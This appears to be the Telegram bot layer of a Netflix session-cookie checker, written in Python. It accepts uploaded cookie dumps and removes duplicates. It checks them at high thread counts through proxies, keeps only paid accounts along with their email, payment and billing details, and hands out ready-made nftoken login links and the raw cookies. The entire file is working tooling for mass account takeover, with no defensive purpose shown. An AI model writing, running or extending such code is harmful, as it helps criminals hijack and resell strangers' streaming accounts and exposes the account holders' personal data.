# ======================================================================
# TELEGRAM BOT LAYER
# The whole original checker above is used unmodified.
# Everything below only wraps it: receives .txt / .zip, de-duplicates,
# runs check_cookies(), stores the hits and serves them in a browser UI.
# ======================================================================
import hashlib
import io
import time
import zipfile
import socketserver
import http.server

try:
    from dotenv import load_dotenv
    load_dotenv()
except Exception:
    pass

BOT_TOKEN = (os.environ.get("BOT_TOKEN") or "").strip()
ALLOWED_CHATS = {
    c.strip() for c in (os.environ.get("ALLOWED_CHAT_IDS") or "").replace(";", ",").split(",") if c.strip()
}

DATA_DIR = (os.environ.get("DATA_DIR") or "/var/data").strip() or "/var/data"
os.makedirs(DATA_DIR, exist_ok=True)
os.chdir(DATA_DIR)

INBOX_DIR = "inbox"
WORK_DIR = "work"
DONE_DIR = "done"
ACC_DIR = "accounts"
SEEN_DB = "seen_netflixids.txt"
SEEN_EMAILS_DB = "seen_emails.txt"

for _d in (INBOX_DIR, WORK_DIR, DONE_DIR, ACC_DIR):
    os.makedirs(_d, exist_ok=True)

MAX_UPLOAD_MB = int(os.environ.get("MAX_UPLOAD_MB", "45") or 45)
MAX_INDIVIDUAL = int(os.environ.get("MAX_INDIVIDUAL", "0") or 0)
NOTIFY_PLANS = (os.environ.get("NOTIFY_PLANS") or "premium,standard,standard_with_ads,basic,mobile")
ALLOWED_FOLDERS = [
    "Premium",
    "Premium (Extra Member)",
    "Standard",
    "Standard With Ads",
    "Basic",
    "Mobile",
]
JOB_LOCK = threading.Lock()
ACC_LOCK = threading.RLock()
STATE = {"running": False, "chat": None, "started": 0, "threads": 0}
THREAD_OVERRIDE = {}
UI_STATE = {}
CURRENT_CHAT = [None]

NF_PHONE = "https://www.netflix.com/unsupported?nftoken={}"
NF_TV = "https://www.netflix.com/tv8?nftoken={}"
NF_PC = "https://www.netflix.com/login?nftoken={}"


def log(msg):
    print(f"[bot] {msg}", flush=True)


def resolve_threads(chat_id=None):
    raw = THREAD_OVERRIDE.get(chat_id)
    if raw is None:
        raw = os.environ.get("THREADS", "0")
    try:
        n = int(str(raw).strip())
    except Exception:
        n = 0
    if n <= 0:
        n = max(8, min(64, (os.cpu_count() or 4) * 8))
    return max(1, min(300, n))


def tg(method, timeout=70, **params):
    if not BOT_TOKEN:
        return {}
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        r = requests.post(url, data=params, timeout=timeout)
        return r.json()
    except Exception as exc:
        log(f"tg {method} failed: {exc}")
        return {}


def send_message(chat_id, text, reply_markup=None):
    text = text or ""
    for chunk_start in range(0, max(len(text), 1), 4000):
        chunk = text[chunk_start:chunk_start + 4000]
        if not chunk:
            continue
        params = {
            "chat_id": chat_id,
            "text": chunk,
            "parse_mode": "HTML",
            "disable_web_page_preview": "true",
        }
        if reply_markup and chunk_start == 0:
            params["reply_markup"] = json.dumps(reply_markup)
        tg("sendMessage", **params)


def send_document(chat_id, path, caption=""):
    try:
        with open(path, "rb") as fh:
            requests.post(
                f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument",
                data={"chat_id": chat_id, "caption": caption[:1000]},
                files={"document": (os.path.basename(path), fh, "text/plain")},
                timeout=300,
            )
    except Exception as exc:
        log(f"sendDocument failed: {exc}")


def send_bytes(chat_id, filename, payload, caption=""):
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument",
            data={"chat_id": chat_id, "caption": caption[:1000]},
            files={"document": (filename, payload.encode("utf-8"), "text/plain")},
            timeout=60,
        )
    except Exception as exc:
        log(f"send_bytes failed: {exc}")


def edit_card(chat_id, message_id, text, keyboard):
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": "true",
    }
    if keyboard:
        payload["reply_markup"] = json.dumps(keyboard)
    tg("editMessageText", **payload)


def answer_cb(cb_id, text=""):
    tg("answerCallbackQuery", callback_query_id=cb_id, text=text[:200])


def is_authorized(chat_id):
    if not ALLOWED_CHATS:
        return True
    return str(chat_id) in ALLOWED_CHATS


def load_seen():
    if not os.path.exists(SEEN_DB):
        return set()
    try:
        with open(SEEN_DB, "r", encoding="utf-8") as f:
            return {line.strip() for line in f if line.strip()}
    except Exception:
        return set()


def append_seen(values):
    if not values:
        return
    with open(SEEN_DB, "a", encoding="utf-8") as f:
        for value in values:
            f.write(value + "\n")


def fingerprint(cookie_value):
    return hashlib.sha1(str(cookie_value).encode("utf-8", "ignore")).hexdigest()


def dedupe_content(content, seen):
    """Return (filtered_netscape_text_or_None, new_fingerprints)."""
    bundles = extract_netflix_cookie_bundles(content)
    if not bundles:
        return None, []
    keep_text = []
    new_ids = []
    for bundle in bundles:
        cookies = bundle.get("cookies") or {}
        key = cookies.get("NetflixId") or bundle.get("netscape_text", "")
        fp = fingerprint(key)
        if fp in seen:
            continue
        seen.add(fp)
        new_ids.append(fp)
        keep_text.append(bundle.get("netscape_text", ""))
    if not keep_text:
        return None, []
    return "\n".join(keep_text) + "\n", new_ids


def safe_name(name):
    cleaned = re.sub(r"[^A-Za-z0-9._-]+", "_", os.path.basename(name or "upload"))
    return cleaned or "upload.txt"


# ----------------------------------------------------------------------
# Account store
# ----------------------------------------------------------------------
def accounts_path(chat_id):
    return os.path.join(ACC_DIR, f"{chat_id}.json")


def load_accounts(chat_id):
    path = accounts_path(chat_id)
    if not os.path.exists(path):
        return []
    try:
        with open(path, "r", encoding="utf-8") as f:
            data = json.load(f)
        return data if isinstance(data, list) else []
    except Exception:
        return []


def save_accounts(chat_id, items):
    path = accounts_path(chat_id)
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(items, f, ensure_ascii=False)
    os.replace(tmp, path)


def store_account(chat_id, info, cookie_text, nftoken_data):
    token = (nftoken_data or {}).get("token") or ""
    _, plan_label = derive_plan_info(info, True)
    email = normalize_output_value(info.get("email"), "unknown")
    country = normalize_output_value(info.get("countryOfSignup"), "UNKNOWN")
    with ACC_LOCK:
        items = load_accounts(chat_id)
        for existing in items:
            if str(existing.get("email", "")).lower() == str(email).lower():
                return
        items.append(
            {
                "email": email,
                "country": country,
                "plan": plan_label,
                "member_since": format_member_since(info.get("memberSince")),
                "next_billing": format_display_date(info.get("nextBillingDate")),
                "payment": normalize_output_value(info.get("paymentMethodType"), "N/A", na_when_false=True),
                "quality": normalize_output_value(info.get("videoQuality")),
                "streams": normalize_output_value((info.get("maxStreams") or "").rstrip("}")),
                "price": normalize_output_value(info.get("planPrice"), "N/A"),
                "hold_status": normalize_output_value(info.get("holdStatus")),
                "extra_member": normalize_output_value(info.get("showExtraMemberSection")),
                "membership_status": normalize_output_value(info.get("membershipStatus")),
                "profiles": normalize_output_value(info.get("profilesDisplay"), "None"),
                "profile_count": info.get("profileCount") or 0,
                "nftoken": token,
                "expires": (nftoken_data or {}).get("expires_at_utc", ""),
                "cookie": cookie_text or "",
                "added": int(time.time()),
            }
        )
        save_accounts(chat_id, items)


# ----------------------------------------------------------------------
# Hook: capture hits, drop On Hold accounts entirely
# ----------------------------------------------------------------------
_original_send_notifications = send_notifications


def send_notifications(config, info, is_subscribed, output_filename, formatted_cookie, raw_cookie_content, nftoken_data=None):
    if not is_subscribed or is_on_hold_account(info):
        return
    chat_id = CURRENT_CHAT[0]
    if chat_id:
        try:
            store_account(chat_id, info, raw_cookie_content, nftoken_data)
        except Exception as exc:
            log(f"store_account failed: {exc}")
    return _original_send_notifications(
        config, info, is_subscribed, output_filename, formatted_cookie, raw_cookie_content, nftoken_data
    )


# ----------------------------------------------------------------------
# Browser UI
# ----------------------------------------------------------------------
def filtered_accounts(chat_id, ftype=None, fval=None):
    items = load_accounts(chat_id)
    if ftype == "plan" and fval:
        return [a for a in items if a.get("plan") == fval]
    if ftype == "country" and fval:
        return [a for a in items if a.get("country") == fval]
    return items


def account_text(acc, pos, total, ftype, fval):
    token = acc.get("nftoken") or ""
    country = acc.get("country") or "UNKNOWN"
    flag = country_code_to_flag(country)
    plan = acc.get("plan") or "Unknown"
    email = _escape_html(acc.get("email") or "unknown")
    status = _escape_html(acc.get("membership_status") or "UNKNOWN")
    count = acc.get("profile_count") or 0
    profiles = _escape_html(acc.get("profiles") or "None")

    phone = NF_PHONE.format(token) if token else "https://www.netflix.com/"
    tv = NF_TV.format(token) if token else "https://www.netflix.com/"
    pc = NF_PC.format(token) if token else "https://www.netflix.com/"

    scope = "All accounts"
    if ftype == "plan" and fval:
        scope = f"Plan · {fval}"
    elif ftype == "country" and fval:
        scope = f"Country · {fval}"

    lines = [
        f"✨ <b>{_escape_html(plan).upper()}</b> ACCOUNT ACCESS",
        "━━━━━━━━━━━━━━━━━━",
        f"<blockquote>📧 <b>Email:</b> <code>{email}</code></blockquote>",
        f"<blockquote>🌍 <b>Country:</b> {_escape_html(country)} {flag}</blockquote>",
        f"<blockquote>📦 <b>Plan:</b> <code>{_escape_html(plan)}</code></blockquote>",
        f"<blockquote>📅 <b>Member Since:</b> {_escape_html(acc.get('member_since') or 'UNKNOWN')}</blockquote>",
        f"<blockquote>⏳ <b>Next Billing:</b> {_escape_html(acc.get('next_billing') or 'UNKNOWN')}</blockquote>",
        f"<blockquote>💳 <b>Payment:</b> {_escape_html(acc.get('payment') or 'N/A')}</blockquote>",
        f"<blockquote>🎞️ <b>Quality:</b> <code>{_escape_html(acc.get('quality') or 'UNKNOWN')}</code></blockquote>",
        f"<blockquote>📺 <b>Streams:</b> {_escape_html(acc.get('streams') or 'UNKNOWN')}</blockquote>",
        f"<blockquote>💰 <b>Price:</b> <code>{_escape_html(acc.get('price') or 'N/A')}</code></blockquote>",
        f"<blockquote>⏸️ <b>Hold Status:</b> {_escape_html(acc.get('hold_status') or 'No')}</blockquote>",
        f"<blockquote>👥 <b>Extra Member:</b> {_escape_html(acc.get('extra_member') or 'No')}</blockquote>",
        f"<blockquote>🛡️ <b>Membership Status:</b> <code>{status}</code></blockquote>",
        f"<blockquote>🎭 <b>Profiles ({count}):</b> {profiles}</blockquote>",
        "━━━━━━━━━━━━━━━━━━",
        f"📱 Phone Login: {phone if token else '<i>unavailable</i>'}",
        f"📺 TV Login: {tv if token else '<i>unavailable</i>'}",
        f"🖥️ PC Login: {pc if token else '<i>unavailable</i>'}",
    ]
    if token and acc.get("expires"):
        lines.append(f"⏳ <b>Valid Till:</b> {_escape_html(acc['expires'])}")
    lines.append("")
    lines.append(f"<i>{_escape_html(scope)} — {pos + 1}/{total}</i>")
    return "\n".join(lines)


def account_keyboard(acc, pos, total, ftype, fval):
    token = acc.get("nftoken") or ""
    rows = []
    if token:
        rows.append(
            [
                {"text": "📱 Phone", "url": NF_PHONE.format(token)},
                {"text": "📺 TV", "url": NF_TV.format(token)},
                {"text": "🖥️ PC", "url": NF_PC.format(token)},
            ]
        )
    rows.append(
        [
            {"text": "🎬 Filter by plan", "callback_data": "a|m|p"},
            {"text": "🌍 Filter by country", "callback_data": "a|m|c"},
        ]
    )
    nav = []
    if pos > 0:
        nav.append({"text": "◀ Previous", "callback_data": f"a|v|{pos - 1}"})
    nav.append({"text": f"{pos + 1} / {total}", "callback_data": "a|v|" + str(pos)})
    if pos < total - 1:
        nav.append({"text": "Next ▶", "callback_data": f"a|v|{pos + 1}"})
    rows.append(nav)
    last = []
    if ftype:
        last.append({"text": "↩ Back", "callback_data": f"a|m|{'p' if ftype == 'plan' else 'c'}"})
        last.append({"text": "✖ Clear filter", "callback_data": "a|x"})
    last.append({"text": "📄 Cookie", "callback_data": f"a|k|{pos}"})
    rows.append(last)
    return {"inline_keyboard": rows}


def show_card(chat_id, idx, message_id=None):
    st = UI_STATE.setdefault(chat_id, {})
    ftype = st.get("ftype")
    fval = st.get("fval")
    items = filtered_accounts(chat_id, ftype, fval)
    if not items:
        text = "📭 <b>No accounts stored yet.</b>\n\nSend a <code>.txt</code> or <code>.zip</code> to start checking."
        kb = {"inline_keyboard": [[{"text": "🎬 Filter by plan", "callback_data": "a|m|p"}, {"text": "🌍 Filter by country", "callback_data": "a|m|c"}]]}
        if message_id:
            edit_card(chat_id, message_id, text, kb)
        else:
            send_message(chat_id, text, kb)
        return
    idx = max(0, min(int(idx), len(items) - 1))
    acc = items[idx]
    text = account_text(acc, idx, len(items), ftype, fval)
    kb = account_keyboard(acc, idx, len(items), ftype, fval)
    if message_id:
        edit_card(chat_id, message_id, text, kb)
    else:
        send_message(chat_id, text, kb)


def show_option_menu(chat_id, kind, message_id):
    items = load_accounts(chat_id)
    if not items:
        edit_card(chat_id, message_id, "📭 No accounts stored yet.", None)
        return
    if kind == "p":
        key, title = "plan", "🎬 Pick a plan"
    else:
        key, title = "country", "🌍 Pick a country"
    counts = {}
    for acc in items:
        value = acc.get(key) or "UNKNOWN"
        counts[value] = counts.get(value, 0) + 1
    options = sorted(counts.items(), key=lambda kv: (-kv[1], kv[0]))
    st = UI_STATE.setdefault(chat_id, {})
    st["opts"] = [opt[0] for opt in options]
    st["opts_kind"] = key
    rows = []
    for i, (value, count) in enumerate(options):
        flag = country_code_to_flag(value) if key == "country" else ""
        label = f"{value} {flag} ({count})".strip()
        rows.append([{"text": label[:60], "callback_data": f"a|{'P' if key == 'plan' else 'C'}|{i}"}])
    rows.append([{"text": "✖ Clear filter", "callback_data": "a|x"}])
    edit_card(chat_id, message_id, f"<b>{title}</b>\n\n{len(items)} account(s) stored.", {"inline_keyboard": rows})


def handle_callback(cb):
    cb_id = cb.get("id")
    message = cb.get("message") or {}
    chat_id = (message.get("chat") or {}).get("id")
    message_id = message.get("message_id")
    data = cb.get("data") or ""
    if not chat_id or not is_authorized(chat_id):
        answer_cb(cb_id, "Not authorized")
        return
    parts = data.split("|")
    action = parts[0] if parts else ""
    try:
        if action == "a":
            kind = parts[1]
            if kind == "v":
                answer_cb(cb_id)
                show_card(chat_id, parts[2], message_id)
            elif kind == "m":
                answer_cb(cb_id)
                show_option_menu(chat_id, parts[2], message_id)
            elif kind in ("P", "C"):
                st = UI_STATE.setdefault(chat_id, {})
                idx = int(parts[2])
                opts = st.get("opts") or []
                if idx < 0 or idx >= len(opts):
                    answer_cb(cb_id, "Expired menu")
                    return
                st["ftype"] = "plan" if kind == "P" else "country"
                st["fval"] = opts[idx]
                answer_cb(cb_id)
                show_card(chat_id, 0, message_id)
            elif kind == "x":
                st = UI_STATE.setdefault(chat_id, {})
                st["ftype"] = None
                st["fval"] = None
                answer_cb(cb_id, "Filter cleared")
                show_card(chat_id, 0, message_id)
            elif kind == "k":
                answer_cb(cb_id, "Sending cookie")
                st = UI_STATE.setdefault(chat_id, {})
                items = filtered_accounts(chat_id, st.get("ftype"), st.get("fval"))
                idx = int(parts[2])
                if 0 <= idx < len(items):
                    acc = items[idx]
                    send_bytes(
                        chat_id,
                        f"{acc.get('country', 'XX')}_{acc.get('email', 'account')}.txt",
                        acc.get("cookie") or "",
                        caption="Netflix cookie",
                    )
        else:
            answer_cb(cb_id)
    except Exception as exc:
        log(f"callback error: {exc}")
        answer_cb(cb_id, "Error")


def build_config(chat_id):
    cfg = copy.deepcopy(DEFAULT_CONFIG)
    cfg["display"]["mode"] = "log"
    cfg["nftoken"] = os.environ.get("NFTOKEN", "both")
    cfg["add_emojis"] = os.environ.get("ADD_EMOJIS", "webhook")
    cfg["notifications"]["telegram"].update(
        {
            "enabled": True,
            "bot_token": BOT_TOKEN,
            "chat_id": str(chat_id),
            "mode": os.environ.get("TG_MODE", "full"),
            "plans": NOTIFY_PLANS,
        }
    )
    cfg["retries"]["error_proxy_attempts"] = int(os.environ.get("RETRY_ATTEMPTS", "3") or 3)
    cfg["retries"]["nftoken_attempts"] = int(os.environ.get("NFTOKEN_ATTEMPTS", "1") or 1)
    cfg["performance"]["request_timeout_seconds"] = int(os.environ.get("REQUEST_TIMEOUT", "15") or 15)
    cfg["performance"]["fallback_account_page"] = os.environ.get("FALLBACK_ACCOUNT_PAGE", "0") == "1"
    cfg["performance"]["retry_incomplete_info"] = os.environ.get("RETRY_INCOMPLETE", "0") == "1"
    cfg["performance"]["nftoken_for_free"] = os.environ.get("NFTOKEN_FOR_FREE", "0") == "1"
    return cfg


def unpack_upload(raw, filename, src_dir):
    files = []
    if filename.lower().endswith(".zip"):
        with zipfile.ZipFile(io.BytesIO(raw)) as zf:
            for info in zf.infolist():
                if info.is_dir():
                    continue
                base = os.path.basename(info.filename)
                if not base.lower().endswith((".txt", ".json")):
                    continue
                target = os.path.join(src_dir, safe_name(base))
                if os.path.exists(target):
                    target = os.path.join(src_dir, f"{int(time.time()*1000)}_{safe_name(base)}")
                with open(target, "wb") as fh:
                    fh.write(zf.read(info))
                files.append(target)
    else:
        target = os.path.join(src_dir, safe_name(filename))
        with open(target, "wb") as fh:
            fh.write(raw)
        files.append(target)
    return files


def email_from_filename(filename):
    stem = os.path.splitext(filename)[0]
    if "_" in stem:
        return stem.split("_", 1)[1].lower()
    return stem.lower()


def collect_results(before):
    results_root = "Results"
    if not os.path.isdir(results_root):
        return {}
    new_dirs = [
        d for d in os.listdir(results_root)
        if d.startswith("Cookies_Method_") and d not in before
    ]
    collected = {}
    seen_emails = set()
    for folder in new_dirs:
        for plan in ALLOWED_FOLDERS:
            plan_dir = os.path.join(results_root, folder, plan)
            if not os.path.isdir(plan_dir):
                continue
            for fn in sorted(os.listdir(plan_dir)):
                if not fn.lower().endswith(".txt"):
                    continue
                key = email_from_filename(fn)
                if key in seen_emails:
                    continue
                seen_emails.add(key)
                collected.setdefault(plan, []).append(os.path.join(plan_dir, fn))
    return collected


def build_zip(collected, stamp):
    out_dir = os.path.join(DONE_DIR, stamp)
    os.makedirs(out_dir, exist_ok=True)
    zip_path = os.path.join(out_dir, f"memberships_{stamp}.zip")
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
        for plan, paths in collected.items():
            for path in paths:
                zf.write(path, arcname=f"{plan}/{os.path.basename(path)}")
    return zip_path


def run_job(chat_id, filename, raw):
    stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    job_dir = os.path.join(WORK_DIR, stamp)
    src_dir = os.path.join(job_dir, "src")
    in_dir = os.path.join(job_dir, "input")
    os.makedirs(src_dir, exist_ok=True)
    os.makedirs(in_dir, exist_ok=True)

    try:
        files = unpack_upload(raw, filename, src_dir)
    except Exception as exc:
        send_message(chat_id, f"❌ Could not read the archive: <code>{_escape_html(exc)}</code>")
        return

    if not files:
        send_message(chat_id, "❌ No <code>.txt</code> or <code>.json</code> files found in the upload.")
        return

    seen = load_seen()
    total_bundles = 0
    dupes = 0
    new_fps = []
    for path in files:
        try:
            with open(path, "r", encoding="utf-8", errors="ignore") as fh:
                content = fh.read()
        except Exception:
            continue
        filtered, fps = dedupe_content(content, seen)
        if filtered is None:
            dupes += 1
            continue
        new_fps.extend(fps)
        total_bundles += len(fps)
        with open(os.path.join(in_dir, safe_name(os.path.basename(path))), "w", encoding="utf-8") as fh:
            fh.write(filtered)

    if total_bundles == 0:
        send_message(
            chat_id,
            f"ℹ️ Nothing new. <b>{len(files)}</b> file(s) read, all cookies already checked before "
            f"(<b>{dupes}</b> duplicate file(s) skipped).",
        )
        return

    append_seen(new_fps)
    threads = resolve_threads(chat_id)
    STATE.update({"running": True, "chat": chat_id, "started": time.time(), "threads": threads})
    CURRENT_CHAT[0] = chat_id
    send_message(
        chat_id,
        "🚀 <b>Job started</b>\n"
        f"• Files: <code>{len(files)}</code> (dupes skipped: <code>{dupes}</code>)\n"
        f"• Cookies: <code>{total_bundles}</code>\n"
        f"• Threads: <code>{threads}</code>\n"
        f"• Proxies: <code>{len(load_proxies())}</code>\n\n"
        "Only <b>membership</b> accounts (Premium / Mobile / Basic / Standard / Standard with ads) are kept. "
        "Free, dead, on-hold and duplicate accounts are dropped.",
    )

    before = set(os.listdir("Results")) if os.path.isdir("Results") else set()
    started = time.time()
    try:
        check_cookies(in_dir, threads, build_config(chat_id))
    except Exception as exc:
        log(f"checker crashed: {exc}")
        send_message(chat_id, f"❌ Checker crashed: <code>{_escape_html(exc)}</code>")
        STATE["running"] = False
        CURRENT_CHAT[0] = None
        return
    elapsed = int(time.time() - started)

    collected = collect_results(before)
    total = sum(len(v) for v in collected.values())

    if total == 0:
        send_message(chat_id, f"📭 No membership accounts found. Finished in <b>{elapsed}s</b>.")
    else:
        zip_path = build_zip(collected, stamp)
        cpm = int(total / elapsed * 60) if elapsed else 0
        lines = [
            "✅ <b>Job finished</b>",
            f"• Accounts stored: <code>{total}</code>",
            f"• Elapsed: <code>{elapsed}s</code> (~<code>{cpm}</code> CPM)",
            "",
            "<b>Breakdown</b>",
        ]
        for plan in ALLOWED_FOLDERS:
            if collected.get(plan):
                lines.append(f"• {plan}: <code>{len(collected[plan])}</code>")
        send_message(chat_id, "\n".join(lines))
        send_document(chat_id, zip_path, caption=f"memberships_{stamp}.zip — {total} account(s)")
        send_message(
            chat_id,
            f"📬 <b>{len(load_accounts(chat_id))}</b> account(s) in your browser.",
            {
                "inline_keyboard": [
                    [{"text": "📂 Browse accounts", "callback_data": "a|v|0"}],
                    [
                        {"text": "🎬 Filter by plan", "callback_data": "a|m|p"},
                        {"text": "🌍 Filter by country", "callback_data": "a|m|c"},
                    ],
                ]
            },
        )
        if MAX_INDIVIDUAL > 0:
            sent = 0
            for plan in ALLOWED_FOLDERS:
                for path in collected.get(plan, []):
                    if sent >= MAX_INDIVIDUAL:
                        break
                    send_document(chat_id, path, caption=f"{plan} — {os.path.basename(path)}")
                    sent += 1

    with open(SEEN_EMAILS_DB, "a", encoding="utf-8") as fh:
        for plan, paths in collected.items():
            for path in paths:
                fh.write(f"{email_from_filename(os.path.basename(path))}\n")

    STATE["running"] = False
    CURRENT_CHAT[0] = None
    shutil.rmtree(job_dir, ignore_errors=True)


HELP_TEXT = (
    "<b>Netflix Cookie Checker Bot</b>\n\n"
    "Send a <code>.txt</code> file or a <code>.zip</code> of cookie files. "
    "Each cookie is checked one by one with a proxy pool and high thread count.\n\n"
    "<b>Output rules</b>\n"
    "• Only membership accounts: Premium, Mobile, Basic, Standard, Standard with ads\n"
    "• Free, dead, on-hold and duplicate accounts are skipped\n"
    "• Already-checked cookies are remembered across restarts\n\n"
    "<b>Browser</b>\n"
    "/accounts — open stored accounts\n"
    "Filter by plan or country, swipe with Previous / Next, pull the cookie\n\n"
    "<b>Other</b>\n"
    "/status — current job\n"
    "/threads 40 — set threads\n"
    "/seen — dedupe store size\n"
    "/proxy — proxy pool size\n"
    "/clear — wipe stored accounts\n"
    "/help — this text"
)


def handle_document(chat_id, doc):
    name = doc.get("file_name") or "upload.txt"
    size = doc.get("file_size") or 0
    if size > MAX_UPLOAD_MB * 1024 * 1024:
        send_message(chat_id, f"❌ File too large ({size // 1024 // 1024} MB). Limit: {MAX_UPLOAD_MB} MB.")
        return
    if not name.lower().endswith((".txt", ".json", ".zip")):
        send_message(chat_id, "❌ Only <code>.txt</code>, <code>.json</code> or <code>.zip</code> accepted.")
        return
    if JOB_LOCK.locked():
        send_message(chat_id, "⏳ A job is already running. Send again when it finishes.")
        return

    info = tg("getFile", file_id=doc["file_id"])
    file_path = ((info.get("result") or {}).get("file_path") or "")
    if not file_path:
        send_message(chat_id, "❌ Could not fetch the file from Telegram.")
        return
    try:
        raw = requests.get(f"https://api.telegram.org/file/bot{BOT_TOKEN}/{file_path}", timeout=300).content
    except Exception as exc:
        send_message(chat_id, f"❌ Download failed: <code>{_escape_html(exc)}</code>")
        return

    def runner():
        with JOB_LOCK:
            try:
                run_job(chat_id, name, raw)
            except Exception as exc:
                log(f"job error: {exc}")
                STATE["running"] = False
                CURRENT_CHAT[0] = None
                send_message(chat_id, f"❌ Job error: <code>{_escape_html(exc)}</code>")

    threading.Thread(target=runner, daemon=True).start()


def handle_command(chat_id, text):
    parts = text.split()
    cmd = parts[0].lower().split("@")[0]
    if cmd in ("/start", "/help"):
        send_message(chat_id, HELP_TEXT)
    elif cmd in ("/accounts", "/browse", "/list"):
        UI_STATE[chat_id] = {"ftype": None, "fval": None}
        show_card(chat_id, 0)
    elif cmd == "/status":
        if STATE["running"]:
            elapsed = int(time.time() - STATE["started"])
            send_message(chat_id, f"🟢 Running for <b>{elapsed}s</b> with <b>{STATE['threads']}</b> threads.")
        else:
            send_message(chat_id, f"💤 Idle. <b>{len(load_accounts(chat_id))}</b> account(s) stored.")
    elif cmd == "/threads":
        if len(parts) > 1:
            try:
                value = max(1, min(300, int(parts[1])))
                THREAD_OVERRIDE[chat_id] = value
                send_message(chat_id, f"⚙️ Threads set to <b>{value}</b>.")
            except Exception:
                send_message(chat_id, "Usage: <code>/threads 40</code>")
        else:
            send_message(chat_id, f"⚙️ Threads: <b>{resolve_threads(chat_id)}</b> (auto = CPU based)")
    elif cmd == "/seen":
        send_message(chat_id, f"🗂 Stored cookie fingerprints: <b>{len(load_seen())}</b>")
    elif cmd == "/proxy":
        send_message(chat_id, f"🌐 Proxies loaded: <b>{len(load_proxies())}</b>")
    elif cmd == "/clear":
        with ACC_LOCK:
            save_accounts(chat_id, [])
        UI_STATE.pop(chat_id, None)
        send_message(chat_id, "🧹 Stored accounts wiped.")
    else:
        send_message(chat_id, "Unknown command. Try /help")


def start_health_server():
    port = os.environ.get("PORT")
    if not port:
        return
    try:
        port_num = int(port)
    except Exception:
        return

    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            body = b"ok"
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):
            pass

    socketserver.ThreadingTCPServer.allow_reuse_address = True
    srv = socketserver.ThreadingTCPServer(("0.0.0.0", port_num), Handler)
    srv.daemon_threads = True
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    log(f"health server on :{port_num}")


def run_telegram_bot():
    if not BOT_TOKEN:
        print("BOT_TOKEN missing. Set it in the environment (.env).")
        return
    os.makedirs(DATA_DIR, exist_ok=True)
    create_base_folders()
    cleanup_stale_temp_files()
    start_health_server()
    me = tg("getMe")
    log(f"starting as @{(me.get('result') or {}).get('username', 'unknown')} | cwd={os.getcwd()} | threads={resolve_threads()}")

    offset = None
    while True:
        try:
            updates = tg("getUpdates", timeout=60, offset=offset, allowed_updates=json.dumps(["message", "callback_query"]))
            for update in updates.get("result") or []:
                offset = update["update_id"] + 1
                if update.get("callback_query"):
                    handle_callback(update["callback_query"])
                    continue
                message = update.get("message") or {}
                chat_id = (message.get("chat") or {}).get("id")
                if not chat_id or not is_authorized(chat_id):
                    if chat_id:
                        send_message(chat_id, "⛔ Not authorized. Add your chat id to ALLOWED_CHAT_IDS.")
                    continue
                if message.get("document"):
                    handle_document(chat_id, message["document"])
                elif message.get("text"):
                    handle_command(chat_id, message["text"].strip())
        except Exception as exc:
            log(f"poll error: {exc}")
            time.sleep(3)


if __name__ == "__main__":
    if os.environ.get("BOT_MODE", "1") == "1":
        try:
            run_telegram_bot()
        except KeyboardInterrupt:
            print("\nStopped by user.")
    else:
        try:
            main()
        except KeyboardInterrupt:
            print("\nStopped by user.")
